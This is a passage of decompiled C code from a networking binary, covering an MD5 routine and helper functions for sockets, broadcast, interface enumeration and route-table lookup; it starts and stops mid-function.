  uVar3 = uVar3 + *param_2 + ((~uVar1 | uVar4) ^ uVar2) + 0xf4292244;
  uVar3 = (uVar3 * 0x40 | uVar3 >> 0x1a) + uVar4;
  uVar1 = uVar1 + param_2[7] + ((~uVar2 | uVar3) ^ uVar4) + 0x432aff97;
  uVar1 = (uVar1 * 0x400 | uVar1 >> 0x16) + uVar3;
  uVar2 = uVar2 + param_2[0xe] + ((~uVar4 | uVar1) ^ uVar3) + 0xab9423a7;
  uVar2 = (uVar2 * 0x8000 | uVar2 >> 0x11) + uVar1;
  uVar4 = uVar4 + param_2[5] + ((~uVar3 | uVar2) ^ uVar1) + 0xfc93a039;
  uVar4 = (uVar4 * 0x200000 | uVar4 >> 0xb) + uVar2;
  uVar3 = uVar3 + param_2[0xc] + ((~uVar1 | uVar4) ^ uVar2) + 0x655b59c3;
  uVar3 = (uVar3 * 0x40 | uVar3 >> 0x1a) + uVar4;
  uVar1 = uVar1 + param_2[3] + ((~uVar2 | uVar3) ^ uVar4) + 0x8f0ccc92;
  uVar1 = (uVar1 * 0x400 | uVar1 >> 0x16) + uVar3;
  uVar2 = (uVar2 + param_2[10] + ((~uVar4 | uVar1) ^ uVar3)) - 0x100b83;
  uVar2 = (uVar2 * 0x8000 | uVar2 >> 0x11) + uVar1;
  uVar4 = uVar4 + param_2[1] + ((~uVar3 | uVar2) ^ uVar1) + 0x85845dd1;
  uVar4 = (uVar4 * 0x200000 | uVar4 >> 0xb) + uVar2;
  uVar3 = uVar3 + param_2[8] + ((~uVar1 | uVar4) ^ uVar2) + 0x6fa87e4f;
  uVar3 = (uVar3 * 0x40 | uVar3 >> 0x1a) + uVar4;
  uVar1 = uVar1 + param_2[0xf] + ((~uVar2 | uVar3) ^ uVar4) + 0xfe2ce6e0;
  uVar1 = (uVar1 * 0x400 | uVar1 >> 0x16) + uVar3;
  uVar2 = uVar2 + param_2[6] + ((~uVar4 | uVar1) ^ uVar3) + 0xa3014314;
  uVar2 = (uVar2 * 0x8000 | uVar2 >> 0x11) + uVar1;
  uVar4 = uVar4 + param_2[0xd] + ((~uVar3 | uVar2) ^ uVar1) + 0x4e0811a1;
  uVar4 = (uVar4 * 0x200000 | uVar4 >> 0xb) + uVar2;
  uVar3 = uVar3 + param_2[4] + ((~uVar1 | uVar4) ^ uVar2) + 0xf7537e82;
  uVar3 = (uVar3 * 0x40 | uVar3 >> 0x1a) + uVar4;
  uVar1 = uVar1 + param_2[0xb] + ((~uVar2 | uVar3) ^ uVar4) + 0xbd3af235;
  uVar1 = (uVar1 * 0x400 | uVar1 >> 0x16) + uVar3;
  uVar2 = uVar2 + param_2[2] + ((~uVar4 | uVar1) ^ uVar3) + 0x2ad7d2bb;
  uVar2 = (uVar2 * 0x8000 | uVar2 >> 0x11) + uVar1;
  uVar4 = uVar4 + param_2[9] + ((~uVar3 | uVar2) ^ uVar1) + 0xeb86d391;
  *param_1 = uVar3 + *param_1;
  param_1[1] = param_1[1] + (uVar4 * 0x200000 | uVar4 >> 0xb) + uVar2;
  param_1[2] = param_1[2] + uVar2;
  param_1[3] = param_1[3] + uVar1;
  return;
}



/* FUNCTION MD5 @ 0805fffd */

uchar * MD5(uchar *d,size_t n,uchar *md)

{
  uchar *puVar1;
  undefined1 local_6c [104];
  
  MD5Init(local_6c);
  MD5Update(local_6c,d,n);
  puVar1 = (uchar *)MD5Final(md,local_6c);
  return puVar1;
}



/* FUNCTION get_hostname @ 08060038 */

undefined1 * get_hostname(void)

{
  int iVar1;
  undefined1 *local_8;
  
  iVar1 = gethostname(hn_0,0xff);
  if (iVar1 < 0) {
    local_8 = (undefined1 *)0x0;
  }
  else {
    local_8 = hn_0;
  }
  return local_8;
}



/* FUNCTION gethostaddr @ 0806006c */

undefined4 gethostaddr(char *param_1,undefined2 *param_2)

{
  hostent *phVar1;
  undefined4 local_c;
  
  if (param_1 == (char *)0x0) {
    param_1 = (char *)get_hostname();
  }
  phVar1 = gethostbyname(param_1);
  if (phVar1 == (hostent *)0x0) {
    local_c = 0xffffffff;
  }
  else {
    memcpy(param_2 + 2,*phVar1->h_addr_list,4);
    *param_2 = 2;
    local_c = 0;
  }
  return local_c;
}



/* FUNCTION getsockerr @ 080600d0 */

undefined4 getsockerr(int param_1)

{
  int iVar1;
  undefined4 local_10;
  socklen_t local_c;
  undefined4 local_8;
  
  local_c = 4;
  iVar1 = getsockopt(param_1,1,4,&local_8,&local_c);
  if (iVar1 < 0) {
    local_10 = 0xffffffff;
  }
  else {
    local_10 = local_8;
  }
  return local_10;
}



/* FUNCTION tcp_connect @ 0806010f */

int tcp_connect(int param_1,sockaddr *param_2,socklen_t param_3)

{
  int iVar1;
  undefined4 local_14;
  undefined4 local_10;
  int local_8;
  
  local_8 = 0;
  iVar1 = is_valid_addr(param_2,param_3);
  if ((iVar1 != 0) && (param_2->sa_family == 2)) {
    if (param_1 < 1) {
      param_1 = socket(2,1,6);
      if (param_1 < 0) {
        logsyserr(0,"tcp_connect","net.c",0x48);
        return -1;
      }
      local_8 = 1;
    }
    local_14 = 1;
    local_10 = 5;
    iVar1 = setsockopt(param_1,1,0xd,&local_14,8);
    if (iVar1 < 0) {
      logsyserr(0,"tcp_connect","net.c",0x50);
    }
    else {
      iVar1 = connect(param_1,param_2,param_3);
      if (-1 < iVar1) {
        return param_1;
      }
      logsyserr(0,"tcp_connect","net.c",0x55);
    }
    if (local_8 != 0) {
      dlog(0,"tcp_connect","net.c",0x61,"close %d",param_1);
      close(param_1);
    }
  }
  return -1;
}



/* FUNCTION tcp_bind @ 08060257 */

int tcp_bind(int param_1,sockaddr *param_2,socklen_t param_3)

{
  int iVar1;
  undefined4 local_c;
  int local_8;
  
  local_8 = 0;
  iVar1 = is_valid_addr(param_2,param_3);
  if ((iVar1 != 0) && (param_2->sa_family == 2)) {
    local_c = 1;
    if (param_1 < 1) {
      param_1 = socket(2,1,6);
      if (param_1 < 0) {
        logsyserr(0,"tcp_bind","net.c",0x74);
        return -1;
      }
      local_8 = 1;
    }
    iVar1 = setsockopt(param_1,1,2,&local_c,4);
    if (iVar1 < 0) {
      logsyserr(0,"tcp_bind","net.c",0x7c);
    }
    else {
      iVar1 = bind(param_1,param_2,param_3);
      if (-1 < iVar1) {
        return param_1;
      }
      logsyserr(0,"tcp_bind","net.c",0x81);
    }
    if (local_8 != 0) {
      close(param_1);
    }
  }
  return -1;
}



/* FUNCTION tcp_listen @ 0806037a */

int tcp_listen(undefined4 param_1,short *param_2,undefined4 param_3)

{
  int iVar1;
  int local_10;
  undefined4 local_c;
  undefined4 local_8;
  
  local_10 = tcp_bind(param_1,param_2,param_3);
  if (local_10 < 0) {
    local_10 = -1;
  }
  else {
    iVar1 = is_valid_addr(param_2,param_3);
    if (iVar1 == 0) {
      local_10 = -1;
    }
    else if (*param_2 == 2) {
      local_c = 1;
      local_8 = 5;
      iVar1 = setsockopt(local_10,1,0xd,&local_c,8);
      if (iVar1 < 0) {
        logsyserr(0,"tcp_listen","net.c",0x9e);
        local_10 = -1;
      }
      else {
        iVar1 = listen(local_10,8);
        if (iVar1 < 0) {
          logsyserr(0,"tcp_listen","net.c",0xa3);
          local_10 = -1;
        }
      }
    }
    else {
      local_10 = -1;
    }
  }
  return local_10;
}



/* FUNCTION udp_connect @ 0806046d */

int udp_connect(int param_1,sockaddr *param_2,undefined4 param_3)

{
  bool bVar1;
  int iVar2;
  int local_c;
  
  bVar1 = false;
  iVar2 = is_valid_addr(param_2,param_3);
  if (iVar2 == 0) {
    local_c = -1;
  }
  else if (param_2->sa_family == 2) {
    if (param_1 < 1) {
      param_1 = socket(2,2,0x11);
      if (param_1 < 0) {
        logsyserr(0,"udp_connect","net.c",0xbb);
        return -1;
      }
      bVar1 = true;
    }
    iVar2 = connect(param_1,param_2,0x10);
    if (iVar2 < 0) {
      logsyserr(0,"udp_connect","net.c",0xc2);
      if (bVar1) {
        close(param_1);
      }
      local_c = -1;
    }
    else {
      local_c = param_1;
    }
  }
  else {
    local_c = -1;
  }
  return local_c;
}



/* FUNCTION udp_bind @ 08060550 */

int udp_bind(int param_1,sockaddr *param_2,socklen_t param_3)

{
  int iVar1;
  long lVar2;
  int *piVar3;
  undefined4 local_44;
  undefined4 local_40;
  sockaddr local_3c;
  undefined4 local_20;
  ushort local_1a;
  int local_18;
  sockaddr *local_14;
  int local_10;
  
  local_10 = 0;
  iVar1 = is_valid_addr(param_2,param_3);
  if (iVar1 == 0) {
    logfail(0,"udp_bind","net.c",0xd9);
    return -1;
  }
  if (param_2->sa_family != 2) {
    return -1;
  }
  local_20 = 1;
  local_14 = param_2;
  if (param_1 < 1) {
    param_1 = socket(2,2,0);
    if (param_1 < 0) {
      logsyserr(0,"udp_bind","net.c",0xe4);
      return -1;
    }
    local_10 = 1;
  }
  iVar1 = setsockopt(param_1,1,2,&local_20,4);
  if (iVar1 < 0) {
    logsyserr(0,"udp_bind","net.c",0xec);
  }
  else if (((byte)param_2->sa_data[2] < 0xe0) || (0xef < (byte)param_2->sa_data[2])) {
    if (*(short *)local_14->sa_data == 0) {
      for (local_18 = 0; local_18 < 100; local_18 = local_18 + 1) {
        lVar2 = random();
        local_1a = (ushort)lVar2;
        if (local_1a < 5000) {
          local_1a = local_1a + 5000;
        }
        *(ushort *)local_14->sa_data = local_1a;
        iVar1 = bind(param_1,param_2,param_3);
        if (-1 < iVar1) break;
        piVar3 = __errno_location();
        if (*piVar3 != 0x16) {
          logsyserr(0,"udp_bind","net.c",0x11a);
          goto LAB_08060800;
        }
      }
      if (local_18 != 100) {
        return param_1;
      }
      logsyserr(0,"udp_bind","net.c",0x123);
    }
    else {
      iVar1 = bind(param_1,param_2,param_3);
      if (-1 < iVar1) {
        return param_1;
      }
      logsyserr(0,"udp_bind","net.c",300);
    }
  }
  else {
    bzero(&local_3c,0x10);
    local_3c.sa_family = 2;
    local_3c.sa_data._2_4_ = htonl(0);
    local_3c.sa_data._0_2_ = *(undefined2 *)param_2->sa_data;
    iVar1 = bind(param_1,&local_3c,0x10);
    if (iVar1 < 0) {
      logsyserr(0,"udp_bind","net.c",0xfd);
    }
    else {
      local_44 = *(undefined4 *)(param_2->sa_data + 2);
      local_40 = 0;
      iVar1 = setsockopt(param_1,0,0x23,&local_44,8);
      if (-1 < iVar1) {
        return param_1;
      }
      logsyserr(0,"udp_bind","net.c",0x105);
    }
  }
LAB_08060800:
  if (local_10 != 0) {
    close(param_1);
  }
  return -1;
}



/* FUNCTION unix_listen @ 08060820 */

int unix_listen(int param_1,char *param_2)

{
  int iVar1;
  sockaddr local_8c [7];
  int local_10;
  
  local_10 = 0;
  if (param_1 < 0) {
    param_1 = socket(1,1,0);
    if (param_1 < 0) {
      logsyserr(0,"unix_listen","net.c",0x144);
      return -1;
    }
    local_10 = 1;
  }
  unlink(param_2);
  bzero(local_8c,0x6e);
  local_8c[0].sa_family = 1;
  strncpy(local_8c[0].sa_data,param_2,0x6b);
  iVar1 = bind(param_1,local_8c,0x6e);
  if (iVar1 == 0) {
    iVar1 = listen(param_1,1);
    if (iVar1 == 0) {
      return param_1;
    }
    logsyserr(0,"unix_listen","net.c",0x156);
  }
  else {
    logsyserr(0,"unix_listen","net.c",0x151);
  }
  if (local_10 != 0) {
    close(param_1);
  }
  return -1;
}



/* FUNCTION unix_connect @ 0806095a */

int unix_connect(int param_1,char *param_2)

{
  size_t sVar1;
  int iVar2;
  int local_90;
  sockaddr local_8c [7];
  socklen_t local_14;
  int local_10;
  
  local_10 = 0;
  if (param_1 < 0) {
    param_1 = socket(1,1,0);
    if (param_1 < 0) {
      logsyserr(0,"unix_connect","net.c",0x16a);
      return -1;
    }
    local_10 = 1;
  }
  bzero(local_8c,0x6e);
  local_8c[0].sa_family = 1;
  strncpy(local_8c[0].sa_data,param_2,0x6b);
  sVar1 = strlen(local_8c[0].sa_data);
  local_14 = sVar1 + 2;
  iVar2 = connect(param_1,local_8c,local_14);
  if (iVar2 == 0) {
    local_90 = param_1;
  }
  else {
    logsyserr(0,"unix_connect","net.c",0x176);
    if (local_10 != 0) {
      close(param_1);
    }
    local_90 = -1;
  }
  return local_90;
}



/* FUNCTION unix_datagram_listen @ 08060a73 */

int unix_datagram_listen(int param_1,char *param_2)

{
  int iVar1;
  int local_90;
  sockaddr local_8c [7];
  int local_10;
  
  local_10 = 0;
  if (param_1 < 0) {
    param_1 = socket(1,2,0);
    if (param_1 < 0) {
      logsyserr(0,"unix_datagram_listen","net.c",0x188);
      return -1;
    }
    local_10 = 1;
  }
  unlink(param_2);
  bzero(local_8c,0x6e);
  local_8c[0].sa_family = 1;
  strncpy(local_8c[0].sa_data,param_2,0x6c);
  iVar1 = bind(param_1,local_8c,0x6e);
  if (iVar1 == 0) {
    local_90 = param_1;
  }
  else {
    logsyserr(0,"unix_datagram_listen","net.c",0x197);
    if (local_10 != 0) {
      close(param_1);
    }
    local_90 = -1;
  }
  return local_90;
}



/* FUNCTION send_ctlmsg @ 08060b7e */

ssize_t send_ctlmsg(undefined4 param_1,char *param_2)

{
  int iVar1;
  size_t sVar2;
  undefined1 *puVar3;
  undefined1 auStack_5c [8];
  ssize_t local_54;
  int local_50;
  int *local_4c;
  uint local_48;
  undefined4 *local_44;
  ssize_t local_40;
  char *local_3c;
  int local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined1 local_2c [8];
  char **local_24;
  undefined4 local_20;
  int *local_1c;
  int local_18;
  
  bzero(local_2c,0x1c);
  bzero(&local_3c,0x10);
  local_3c = param_2;
  sVar2 = strlen(param_2);
  puVar3 = auStack_5c;
  local_38 = sVar2 + 1;
  local_34 = *(undefined4 *)(param_2 + 0x28);
  local_30 = *(undefined4 *)(param_2 + 0x2c);
  local_24 = &local_3c;
  local_20 = 2;
  if (*(int *)(param_2 + 0x24) != 0) {
    local_50 = *(int *)(param_2 + 0x24) * 4 + 0xc;
    iVar1 = -(*(int *)(param_2 + 0x24) * 4 + 0x2aU & 0xfffffff0);
    puVar3 = auStack_5c + iVar1;
    local_4c = (int *)(auStack_5c + iVar1 + 0xc);
    *local_4c = local_50;
    *(undefined4 *)(local_2c + iVar1 + -0x20) = 1;
    *(undefined4 *)(local_2c + iVar1 + -0x1c) = 1;
    local_44 = (undefined4 *)(local_2c + iVar1 + -0x18);
    for (local_48 = 0; local_48 < *(uint *)(param_2 + 0x24); local_48 = local_48 + 1) {
      *local_44 = *(undefined4 *)(local_48 * 4 + *(int *)(param_2 + 0x20));
      local_44 = local_44 + 1;
    }
    local_1c = local_4c;
    local_18 = local_50;
  }
  *(undefined4 *)(puVar3 + -8) = 0;
  *(undefined1 **)(puVar3 + -0xc) = local_2c;
  *(undefined4 *)(puVar3 + -0x10) = param_1;
  *(undefined4 *)(puVar3 + -0x14) = 0x8060c94;
  local_54 = sendmsg(*(int *)(puVar3 + -0x10),*(msghdr **)(puVar3 + -0xc),*(int *)(puVar3 + -8));
  if (local_54 < 0) {
    local_40 = local_54;
    *(undefined4 *)(puVar3 + -4) = 0x1c8;
    *(char **)(puVar3 + -8) = "net.c";
    *(char **)(puVar3 + -0xc) = "send_ctlmsg";
    *(undefined4 *)(puVar3 + -0x10) = 0;
    *(undefined4 *)(puVar3 + -0x14) = 0x8060cb6;
    logsyserr();
    local_54 = -1;
  }
  return local_54;
}



/* FUNCTION recv_ctlmsg @ 08060cd0 */

ssize_t recv_ctlmsg(undefined4 param_1,int param_2)

{
  int iVar1;
  size_t sVar2;
  undefined1 *puVar3;
  undefined1 auStack_105c [12];
  ssize_t local_1050;
  int local_104c;
  undefined1 *local_1048;
  ssize_t local_1044;
  uint local_1040;
  undefined1 local_103c;
  undefined1 auStack_103b [4103];
  undefined1 *local_34;
  undefined4 local_30;
  undefined1 local_2c [8];
  undefined1 **local_24;
  undefined4 local_20;
  undefined1 *local_1c;
  int local_18;
  undefined4 local_14;
  
  bzero(&local_34,8);
  bzero(local_2c,0x1c);
  puVar3 = auStack_105c;
  local_34 = &local_103c;
  local_30 = 0x1000;
  local_24 = &local_34;
  local_20 = 1;
  if (*(int *)(param_2 + 0x24) != 0) {
    iVar1 = *(int *)(param_2 + 0x24) * 4;
    local_18 = iVar1 + 0xc;
    local_104c = local_18;
    iVar1 = -(iVar1 + 0x2aU & 0xfffffff0);
    puVar3 = auStack_105c + iVar1;
    local_1c = auStack_105c + iVar1 + 0xc;
    local_1048 = local_1c;
    local_14 = 0;
  }
  *(undefined4 *)(puVar3 + -8) = 0;
  *(undefined1 **)(puVar3 + -0xc) = local_2c;
  *(undefined4 *)(puVar3 + -0x10) = param_1;
  *(undefined4 *)(puVar3 + -0x14) = 0x8060d83;
  local_1040 = recvmsg(*(int *)(puVar3 + -0x10),*(msghdr **)(puVar3 + -0xc),*(int *)(puVar3 + -8));
  if ((int)local_1040 < 0) {
    *(undefined4 *)(puVar3 + -4) = 0x1eb;
    *(char **)(puVar3 + -8) = "net.c";
    *(char **)(puVar3 + -0xc) = "recv_ctlmsg";
    *(undefined4 *)(puVar3 + -0x10) = 0;
    *(undefined4 *)(puVar3 + -0x14) = 0x8060dab;
    logsyserr();
    local_1050 = -1;
  }
  else {
    local_1044 = local_1040;
    *(undefined4 *)(puVar3 + -8) = 0x20;
    *(undefined1 **)(puVar3 + -0xc) = &local_103c;
    *(int *)(puVar3 + -0x10) = param_2;
    *(undefined4 *)(puVar3 + -0x14) = 0x8060ddd;
    strncpy(*(char **)(puVar3 + -0x10),*(char **)(puVar3 + -0xc),*(size_t *)(puVar3 + -8));
    *(int *)(puVar3 + -0x10) = param_2;
    *(undefined4 *)(puVar3 + -0x14) = 0x8060deb;
    sVar2 = strlen(*(char **)(puVar3 + -0x10));
    local_1040 = (local_1040 - sVar2) - 1;
    if (*(uint *)(param_2 + 0x2c) < local_1040) {
      local_1040 = *(uint *)(param_2 + 0x2c);
    }
    *(uint *)(puVar3 + -8) = local_1040;
    *(int *)(puVar3 + -0x10) = param_2;
    *(undefined4 *)(puVar3 + -0x14) = 0x8060e33;
    sVar2 = strlen(*(char **)(puVar3 + -0x10));
    *(undefined1 **)(puVar3 + -0xc) = auStack_103b + sVar2;
    *(undefined4 *)(puVar3 + -0x10) = *(undefined4 *)(param_2 + 0x28);
    *(undefined4 *)(puVar3 + -0x14) = 0x8060e46;
    memcpy(*(void **)(puVar3 + -0x10),*(void **)(puVar3 + -0xc),*(size_t *)(puVar3 + -8));
    *(uint *)(param_2 + 0x2c) = local_1040;
    if (local_18 != 0) {
      *(int *)(puVar3 + -8) = local_18 + -0xc;
      *(undefined1 **)(puVar3 + -0xc) = local_1c + 0xc;
      *(undefined4 *)(puVar3 + -0x10) = *(undefined4 *)(param_2 + 0x20);
      *(undefined4 *)(puVar3 + -0x14) = 0x8060e77;
      memcpy(*(void **)(puVar3 + -0x10),*(void **)(puVar3 + -0xc),*(size_t *)(puVar3 + -8));
    }
    local_1050 = local_1044;
  }
  return local_1050;
}



/* FUNCTION broadcast @ 08060e9d */

ssize_t broadcast(int param_1,void *param_2,size_t param_3,int param_4,undefined4 param_5)

{
  int iVar1;
  socklen_t __addr_len;
  ssize_t local_18;
  int local_14;
  undefined4 local_c;
  ssize_t local_8;
  
  local_8 = -1;
  local_c = 1;
  iVar1 = setsockopt(param_1,1,6,&local_c,4);
  if (iVar1 < 0) {
    logsyserr(0,"broadcast","net.c",0x208);
    local_18 = -1;
  }
  else {
    iVar1 = get_ifi_info(param_1,4);
    if (iVar1 == 0) {
      logfail(0,"broadcast","net.c",0x20d);
      local_18 = -1;
    }
    else {
      local_14 = iVar1;
      while (local_14 != 0) {
        if (*(int *)(local_14 + 0x24) == 0) {
          local_14 = *(int *)(local_14 + 0x2c);
        }
        else {
          setsockport(*(undefined4 *)(local_14 + 0x24),param_5);
          __addr_len = socklen(*(undefined4 *)(local_14 + 0x24));
          local_8 = sendto(param_1,param_2,param_3,param_4,*(sockaddr **)(local_14 + 0x24),
                           __addr_len);
          if (local_8 < 0) {
            logsyserr(0,"broadcast","net.c",0x219);
            break;
          }
          local_14 = *(int *)(local_14 + 0x2c);
        }
      }
      free_ifi_info(iVar1);
      local_18 = local_8;
    }
  }
  return local_18;
}



/* FUNCTION wait_socket @ 08060fe2 */

int wait_socket(int param_1,short param_2,int param_3)

{
  int local_14;
  pollfd local_c;
  
  local_c.fd = param_1;
  local_c.events = param_2;
  local_c.revents = 0;
  local_14 = poll(&local_c,1,param_3);
  if (0 < local_14) {
    local_14 = (int)local_c.revents;
  }
  return local_14;
}



/* FUNCTION ifaddr_match @ 0806102c */

undefined4 ifaddr_match(short *param_1,short *param_2)

{
  undefined4 local_10;
  
  if (*param_1 == *param_2) {
    if ((*param_1 == 2) &&
       ((*(int *)(param_1 + 2) == 0 || (*(int *)(param_1 + 2) == *(int *)(param_2 + 2))))) {
      local_10 = 1;
    }
    else {
      local_10 = 0;
    }
  }
  else {
    local_10 = 0;
  }
  return local_10;
}



/* FUNCTION get_ifi_info @ 08061090 */

undefined4 get_ifi_info(int param_1,uint param_2)

{
  void *pvVar1;
  int iVar2;
  int *piVar3;
  char *pcVar4;
  void *pvVar5;
  undefined4 *puVar6;
  socklen_t local_130;
  sockaddr local_12c [8];
  short *local_a0;
  undefined4 local_9c [4];
  short local_8c [14];
  char *local_70;
  size_t local_6c;
  char *local_68;
  char *local_60;
  undefined1 local_5c [28];
  char *local_40;
  char *local_3c;
  uint local_38;
  size_t local_34;
  size_t local_30;
  uint local_2c;
  undefined4 *local_28;
  undefined4 local_24;
  void *local_20;
  
  local_130 = 0x80;
  iVar2 = getsockname(param_1,local_12c,&local_130);
  if (iVar2 < 0) {
    return 0;
  }
  local_2c = (uint)local_12c[0].sa_family;
  local_34 = 0;
  local_30 = 0xc80;
  do {
    local_68 = malloc(local_30);
    if (local_68 == (char *)0x0) {
      return 0;
    }
    local_6c = local_30;
    local_40 = local_68;
    iVar2 = ioctl(param_1,0x8912,&local_6c);
    if (iVar2 < 0) {
      piVar3 = __errno_location();
      if ((*piVar3 != 0x16) || (local_34 != 0)) {
        logfail(0,"get_ifi_info","net.c",0x263);
        return 0;
      }
    }
    else {
      if (local_6c == local_34) {
        local_24 = 0;
        local_28 = &local_24;
        local_5c[0] = 0;
        local_3c = local_40;
        while( true ) {
          do {
            do {
              if (local_40 + local_6c <= local_3c) {
                free(local_40);
                return local_24;
              }
              local_70 = local_3c;
              local_30 = 0x10;
              pcVar4 = local_3c + 0x10;
              local_3c = local_3c + 0x20;
              iVar2 = ifaddr_match(local_12c,pcVar4);
            } while ((iVar2 == 0) ||
                    ((local_60 = strchr(local_70,0x3a), local_60 != (char *)0x0 &&
                     ((param_2 & 1) == 0))));
            memcpy(local_5c,local_70,0x10);
            pcVar4 = local_70;
            puVar6 = local_9c;
            for (iVar2 = 8; iVar2 != 0; iVar2 = iVar2 + -1) {
              *puVar6 = *(undefined4 *)pcVar4;
              pcVar4 = pcVar4 + 4;
              puVar6 = puVar6 + 1;
            }
            ioctl(param_1,0x8913,local_9c);
            local_38 = (uint)local_8c[0];
          } while ((((local_38 ^ 1) & 1) != 0) || (((local_38 & 8) != 0 && ((param_2 & 2) == 0))));
          local_20 = calloc(1,0x30);
          if (local_20 == (void *)0x0) break;
          *local_28 = local_20;
          local_28 = (undefined4 *)((int)local_20 + 0x2c);
          *(short *)((int)local_20 + 0x1a) = (short)local_38;
          memcpy(local_20,local_70,0x10);
          pvVar1 = local_20;
          *(undefined1 *)((int)local_20 + 0xf) = 0;
          if ((*(short *)(local_70 + 0x10) == 2) &&
             (local_a0 = (short *)(local_70 + 0x10), *(int *)((int)local_20 + 0x1c) == 0)) {
            pvVar5 = calloc(1,0x10);
            *(void **)((int)pvVar1 + 0x1c) = pvVar5;
            local_a0[1] = local_12c[0].sa_data._0_2_;
            memcpy(*(void **)((int)local_20 + 0x1c),local_a0,0x10);
            if (((local_38 & 2) != 0) && ((param_2 & 4) != 0)) {
              ioctl(param_1,0x8919,local_9c);
              pvVar1 = local_20;
              local_a0 = local_8c;
              pvVar5 = calloc(1,0x10);
              *(void **)((int)pvVar1 + 0x24) = pvVar5;
              memcpy(*(void **)((int)local_20 + 0x24),local_a0,0x10);
            }
            if (((local_38 & 0x10) != 0) && ((param_2 & 8) != 0)) {
              ioctl(param_1,0x8917,local_9c);
              pvVar1 = local_20;
              local_a0 = local_8c;
              pvVar5 = calloc(1,0x10);
              *(void **)((int)pvVar1 + 0x28) = pvVar5;
              memcpy(*(void **)((int)local_20 + 0x28),local_a0,0x10);
            }
            if ((param_2 & 0x10) != 0) {
              ioctl(param_1,0x891b,local_9c);
              pvVar1 = local_20;
              local_a0 = local_8c;
              pvVar5 = calloc(1,0x10);
              *(void **)((int)pvVar1 + 0x20) = pvVar5;
              memcpy(*(void **)((int)local_20 + 0x20),local_a0,0x10);
            }
          }
        }
        return local_24;
      }
      local_34 = local_6c;
    }
    local_30 = local_30 + 0x140;
    free(local_40);
  } while( true );
}



/* FUNCTION free_ifi_info @ 080614c3 */

void free_ifi_info(void *param_1)

{
  void *pvVar1;
  void *local_8;
  
  local_8 = param_1;
  while (local_8 != (void *)0x0) {
    if (*(int *)((int)local_8 + 0x1c) != 0) {
      free(*(void **)((int)local_8 + 0x1c));
    }
    if (*(int *)((int)local_8 + 0x24) != 0) {
      free(*(void **)((int)local_8 + 0x24));
    }
    if (*(int *)((int)local_8 + 0x28) != 0) {
      free(*(void **)((int)local_8 + 0x28));
    }
    if (*(int *)((int)local_8 + 0x20) != 0) {
      free(*(void **)((int)local_8 + 0x20));
    }
    pvVar1 = *(void **)((int)local_8 + 0x2c);
    free(local_8);
    local_8 = pvVar1;
  }
  return;
}



/* FUNCTION is_lan_addr @ 08061565 */

undefined4 is_lan_addr(short param_1)

{
  undefined4 local_8;
  
  if (((char)param_1 == '\n') || ((char)param_1 == '\x7f')) {
    local_8 = 1;
  }
  else if (param_1 == -0x5740) {
    local_8 = 1;
  }
  else {
    local_8 = 0;
  }
  return local_8;
}



/* FUNCTION ifi_dest_match @ 080615a8 */

int ifi_dest_match(int param_1,short *param_2)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  undefined4 uVar4;
  int iVar5;
  int local_1c;
  int local_18;
  uint local_14;
  int local_8;
  
  local_8 = 0;
  if (**(short **)(param_1 + 0x1c) == *param_2) {
    if (*param_2 == 2) {
      uVar1 = *(uint *)(*(int *)(param_1 + 0x1c) + 4);
      uVar2 = *(uint *)(*(int *)(param_1 + 0x20) + 4);
      uVar3 = *(uint *)(param_2 + 2);
      if ((uVar1 & uVar2) == (uVar2 & uVar3)) {
        local_8 = 5;
      }
      else {
        local_14 = 0xff;
        for (local_18 = 0; local_18 < 3; local_18 = local_18 + 1) {
          if ((uVar1 & local_14) == (local_14 & uVar3)) {
            local_8 = local_8 + 1;
          }
          local_14 = CONCAT31((int3)local_14,0xff);
        }
        iVar5 = is_lan_addr(uVar1);
        if ((iVar5 == 0) && (iVar5 = is_lan_addr(uVar3), iVar5 == 0)) {
          local_8 = local_8 + 2;
        }
      }
    }
    local_1c = local_8;
  }
  else {
    uVar4 = sock_ntop_host(*(undefined4 *)(param_1 + 0x1c),0x10,**(undefined2 **)(param_1 + 0x1c),
                           *param_2);
    dlog(0,"ifi_dest_match","net.c",0x2ef,"matching interface: %s(%d) not the same family(%d)\n",
         uVar4);
    local_1c = -1;
  }
  return local_1c;
}



/* FUNCTION findsaddr @ 080616ca */

undefined1 * findsaddr(int param_1)

{
  char *pcVar1;
  int iVar2;
  undefined1 *local_230;
  char local_22c [256];
  char local_12c [256];
  uint local_2c;
  uint local_28;
  uint local_24;
  uint local_20;
  uint local_1c;
  FILE *local_18;
  int local_14;
  int local_10;
  
  local_20 = 0xffffffff;
  local_18 = fopen(route,"r");
  if (local_18 == (FILE *)0x0) {
    dlog(0,"findsaddr","net.c",799,"open %s: %m\n",route);
    local_230 = (undefined1 *)0x0;
  }
  else {
    local_14 = 0;
    local_1c = 0;
    device_15 = '\0';
    while (pcVar1 = fgets(local_12c,0x100,local_18), pcVar1 != (char *)0x0) {
      local_14 = local_14 + 1;
      if ((local_14 != 1) || (iVar2 = strncmp(local_12c,"Iface",5), iVar2 != 0)) {
        local_10 = sscanf(local_12c,"%s %x %x %*s %*s %*s %*s %x",local_22c,&local_24,&local_2c,
                          &local_28);
        if (local_10 != 4) {
          dlog(0,"findsaddr","net.c",0x32d,"junk in buffer");
          return (undefined1 *)0x0;
        }
        if (((*(uint *)(param_1 + 4) & local_28) == local_24) &&
           (((local_1c < local_28 || (local_1c == 0)) && (local_2c < local_20)))) {
          local_1c = local_28;
          strcpy(&device_15,local_22c);
          local_20 = local_2c;
        }
      }
    }
    fclose(local_18);
    if (device_15 == '\0') {
      dlog(0,"findsaddr","net.c",0x33a,"no matching route!");
      local_230 = (undefined1 *)0x0;
    }
    else {
      local_230 = &device_15;
    }
  }
  return local_230;
}



/* FUNCTION ifi_select @ 080618a3 */

char * ifi_select(undefined4 param_1,short *param_2)

{
  char *pcVar1;
  char *__s2;
  int iVar2;
  void *pvVar3;
  char *local_1c;
  char *local_18;
  char *local_10;
  
  local_10 = (char *)0x0;
  pcVar1 = (char *)get_ifi_info(param_1,0x12);
  if (pcVar1 == (char *)0x0) {
    local_1c = (char *)0x0;
  }
  else {
    if ((*param_2 == 2) && (__s2 = (char *)findsaddr(param_2), __s2 != (char *)0x0)) {
      for (local_18 = pcVar1; local_18 != (char *)0x0; local_18 = *(char **)(local_18 + 0x2c)) {
        iVar2 = strcmp(local_18,__s2);
        if (iVar2 == 0) {
          local_10 = malloc(0x30);
          if (local_10 != (char *)0x0) {
            bzero(local_10,0x30);
            strcpy(local_10,local_18);
            pvVar3 = malloc(0x10);
            *(void **)(local_10 + 0x1c) = pvVar3;
